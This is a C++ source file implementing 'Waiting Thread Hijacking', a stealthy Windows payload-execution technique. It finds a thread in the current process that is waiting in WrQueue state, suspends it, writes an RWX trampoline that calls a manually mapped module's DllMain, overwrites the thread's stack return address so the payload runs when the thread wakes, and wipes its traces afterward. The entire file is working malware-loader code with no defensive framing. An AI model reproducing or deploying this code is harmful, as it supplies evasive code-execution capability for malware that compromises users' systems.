/*
 * wth.cpp – Waiting Thread Hijacking implementation.
 *
 * Enumerates threads in the current process via NtQuerySystemInformation,
 * finds one blocked in WrQueue state, reads its RSP via GetThreadContext,
 * builds a trampoline that calls the mapped payload, and overwrites the
 * return address on the stack so that the payload executes when the thread
 * wakes up.
 */

#include "wth.h"
#include "ntdefs.h"

#include <cstring>

/* ================================================================== */
/*  x64 trampoline layout (position-independent, patched at runtime)  */
/* ================================================================== */

/*
 * The trampoline is a tiny code stub allocated in RWX memory.
 * It performs:
 *
 *   sub  rsp, 0x28                          ; shadow space
 *   mov  rcx, <mapped_base>                 ; arg1 = hinstDLL
 *   mov  edx, 1                             ; arg2 = DLL_PROCESS_ATTACH
 *   xor  r8d, r8d                           ; arg3 = lpvReserved = 0
 *   mov  rax, <entry_point>                 ; target
 *   call rax                                ; DllMain(...)
 *   add  rsp, 0x28                          ; tear down shadow space
 *   mov  rax, <original_return_address>     ; where to go next
 *   jmp  rax                                ; resume normal flow
 */

#pragma pack(push, 1)
struct Trampoline {
    /* sub rsp, 0x28 */
    uint8_t  sub_rsp[4]      = { 0x48, 0x83, 0xEC, 0x28 };

    /* mov rcx, imm64  (mapped base → hinstDLL) */
    uint8_t  mov_rcx[2]      = { 0x48, 0xB9 };
    uint64_t mapped_base      = 0;

    /* mov edx, 1  (DLL_PROCESS_ATTACH) */
    uint8_t  mov_edx[1]      = { 0xBA };
    uint32_t attach_reason    = 1;

    /* xor r8d, r8d  (lpvReserved = NULL) */
    uint8_t  xor_r8d[3]      = { 0x45, 0x31, 0xC0 };

    /* mov rax, imm64  (entry point) */
    uint8_t  mov_rax_ep[2]   = { 0x48, 0xB8 };
    uint64_t entry_point      = 0;

    /* call rax */
    uint8_t  call_rax[2]     = { 0xFF, 0xD0 };

    /* add rsp, 0x28 */
    uint8_t  add_rsp[4]      = { 0x48, 0x83, 0xC4, 0x28 };

    /* mov rax, imm64  (original return address) */
    uint8_t  mov_rax_ret[2]  = { 0x48, 0xB8 };
    uint64_t original_ret     = 0;

    /* jmp rax */
    uint8_t  jmp_rax[2]      = { 0xFF, 0xE0 };
};
#pragma pack(pop)

static_assert(sizeof(Trampoline) < 128, "Trampoline too large");

/* ================================================================== */
/*  Internal helpers                                                   */
/* ================================================================== */

namespace {

/* Snapshot of one candidate thread.                                  */
struct CandidateThread {
    DWORD tid;
    bool  found;
};

/* ---- Find a WrQueue thread in the current process ---------------- */
CandidateThread FindWrQueueThread()
{
    CandidateThread result = { 0, false };

    auto pNtQSI = reinterpret_cast<pfnNtQuerySystemInformation>(
        NtFunc("NtQuerySystemInformation"));

    if (!pNtQSI)
        return result;

    const DWORD myPid = GetCurrentProcessId();
    const DWORD myTid = GetCurrentThreadId();

    /* Iteratively allocate until the buffer is large enough.         */
    ULONG bufSize = 1 << 20;  /* Start with 1 MiB. */
    PVOID buf     = nullptr;
    NTSTATUS st   = STATUS_INFO_LENGTH_MISMATCH;

    for (int attempt = 0; attempt < 8 && st == STATUS_INFO_LENGTH_MISMATCH; ++attempt) {
        if (buf) {
            VirtualFree(buf, 0, MEM_RELEASE);
            buf = nullptr;
        }
        bufSize <<= 1;
        buf = VirtualAlloc(nullptr, bufSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!buf)
            return result;

        ULONG retLen = 0;
        st = pNtQSI(5 /* SystemProcessInformation */, buf, bufSize, &retLen);
    }

    if (!NT_SUCCESS(st)) {
        VirtualFree(buf, 0, MEM_RELEASE);
        return result;
    }

    /* Walk the linked list of SYSTEM_PROCESS_INFORMATION_EX blocks.  */
    auto proc = reinterpret_cast<PSYSTEM_PROCESS_INFORMATION_EX>(buf);
    bool done = false;

    while (!done) {
        if (reinterpret_cast<ULONG_PTR>(proc->UniqueProcessId) == myPid) {
            /* Found our process – now scan its threads.              */
            for (ULONG i = 0; i < proc->NumberOfThreads; ++i) {
                const auto &t = proc->Threads[i];
                DWORD tid = static_cast<DWORD>(
                    reinterpret_cast<ULONG_PTR>(t.ClientId.UniqueThread));

                /* Skip our own thread.                               */
                if (tid == myTid)
                    continue;

                /* Must be in Waiting state with WrQueue reason.      */
                if (t.ThreadState == static_cast<ULONG>(Waiting) &&
                    t.WaitReason  == static_cast<ULONG>(WrQueue))
                {
                    result.tid   = tid;
                    result.found = true;
                    break;
                }
            }
            break; /* No need to look at other processes.             */
        }

        if (proc->NextEntryOffset == 0)
            done = true;
        else
            proc = reinterpret_cast<PSYSTEM_PROCESS_INFORMATION_EX>(
                reinterpret_cast<uint8_t *>(proc) + proc->NextEntryOffset);
    }

    /* Securely wipe and free the snapshot buffer.                    */
    SecureZeroMemory(buf, bufSize);
    VirtualFree(buf, 0, MEM_RELEASE);

    return result;
}

/* ---- Allocate RWX trampoline and patch addresses ----------------- */
LPVOID BuildTrampoline(uint64_t entryPoint,
                       uint64_t mappedBase,
                       uint64_t originalRet,
                       SIZE_T  &outSize)
{
    outSize = sizeof(Trampoline);

    /* Round up to page size. */
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    SIZE_T allocSize = (outSize + si.dwPageSize - 1) & ~(SIZE_T)(si.dwPageSize - 1);

    LPVOID mem = VirtualAlloc(nullptr, allocSize,
                              MEM_COMMIT | MEM_RESERVE,
                              PAGE_EXECUTE_READWRITE);
    if (!mem)
        return nullptr;

    Trampoline t;
    t.mapped_base = mappedBase;
    t.entry_point = entryPoint;
    t.original_ret = originalRet;

    memcpy(mem, &t, sizeof(t));

    /* Flush instruction cache for the written region.                */
    FlushInstructionCache(GetCurrentProcess(), mem, sizeof(t));

    outSize = allocSize;
    return mem;
}

} /* anonymous namespace */

/* ================================================================== */
/*  Public API                                                         */
/* ================================================================== */

namespace wth {

bool FindAndHijack(LPVOID entryPoint,
                   LPVOID mappedBase,
                   HijackContext &ctx)
{
    memset(&ctx, 0, sizeof(ctx));

    /* 1. Find a suitable WrQueue thread. */
    auto candidate = FindWrQueueThread();
    if (!candidate.found)
        return false;

    ctx.threadId = candidate.tid;

    /* 2. Open the thread with full access. */
    ctx.hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, candidate.tid);
    if (!ctx.hThread)
        return false;

    /* 3. Suspend the thread. */
    if (SuspendThread(ctx.hThread) == static_cast<DWORD>(-1)) {
        CloseHandle(ctx.hThread);
        ctx.hThread = nullptr;
        return false;
    }

    /* 4. Get thread context – we need RSP. */
    CONTEXT threadCtx;
    memset(&threadCtx, 0, sizeof(threadCtx));
    threadCtx.ContextFlags = CONTEXT_CONTROL;

    if (!GetThreadContext(ctx.hThread, &threadCtx)) {
        ResumeThread(ctx.hThread);
        CloseHandle(ctx.hThread);
        ctx.hThread = nullptr;
        return false;
    }

    uint64_t rsp = threadCtx.Rsp;

    /* 5. Read the current return address at [RSP]. */
    uint64_t origRetAddr = 0;
    SIZE_T bytesRead = 0;
    if (!ReadProcessMemory(GetCurrentProcess(),
                           reinterpret_cast<LPCVOID>(rsp),
                           &origRetAddr,
                           sizeof(origRetAddr),
                           &bytesRead) ||
        bytesRead != sizeof(origRetAddr))
    {
        ResumeThread(ctx.hThread);
        CloseHandle(ctx.hThread);
        ctx.hThread = nullptr;
        return false;
    }

    ctx.originalRetAddr = origRetAddr;

    /* 6. Build the trampoline. */
    SIZE_T trampoSize = 0;
    ctx.trampolineBase = BuildTrampoline(
        reinterpret_cast<uint64_t>(entryPoint),
        reinterpret_cast<uint64_t>(mappedBase),
        origRetAddr,
        trampoSize);

    if (!ctx.trampolineBase) {
        ResumeThread(ctx.hThread);
        CloseHandle(ctx.hThread);
        ctx.hThread = nullptr;
        return false;
    }
    ctx.trampolineSize = trampoSize;

    /* 7. Overwrite [RSP] with the trampoline address. */
    uint64_t trampoAddr = reinterpret_cast<uint64_t>(ctx.trampolineBase);
    SIZE_T bytesWritten = 0;
    if (!WriteProcessMemory(GetCurrentProcess(),
                            reinterpret_cast<LPVOID>(rsp),
                            &trampoAddr,
                            sizeof(trampoAddr),
                            &bytesWritten) ||
        bytesWritten != sizeof(trampoAddr))
    {
        /* Attempt to restore the original return address. */
        WriteProcessMemory(GetCurrentProcess(),
                           reinterpret_cast<LPVOID>(rsp),
                           &origRetAddr,
                           sizeof(origRetAddr),
                           nullptr);
        ResumeThread(ctx.hThread);
        VirtualFree(ctx.trampolineBase, 0, MEM_RELEASE);
        CloseHandle(ctx.hThread);
        memset(&ctx, 0, sizeof(ctx));
        return false;
    }

    /* Flush instruction cache around the modified stack area.        */
    FlushInstructionCache(GetCurrentProcess(),
                          reinterpret_cast<LPCVOID>(rsp),
                          sizeof(uint64_t));

    /* 8. Resume the thread – it will eventually wake and hit the
     *    trampoline, which calls our payload then returns to the
     *    original address.                                           */
    ResumeThread(ctx.hThread);

    return true;
}

void Cleanup(HijackContext &ctx)
{
    if (ctx.trampolineBase) {
        /* Zero the trampoline before freeing. */
        SecureZeroMemory(ctx.trampolineBase, ctx.trampolineSize);
        VirtualFree(ctx.trampolineBase, 0, MEM_RELEASE);
        ctx.trampolineBase = nullptr;
    }

    if (ctx.hThread) {
        CloseHandle(ctx.hThread);
        ctx.hThread = nullptr;
    }

    SecureZeroMemory(&ctx, sizeof(ctx));
}

} /* namespace wth */
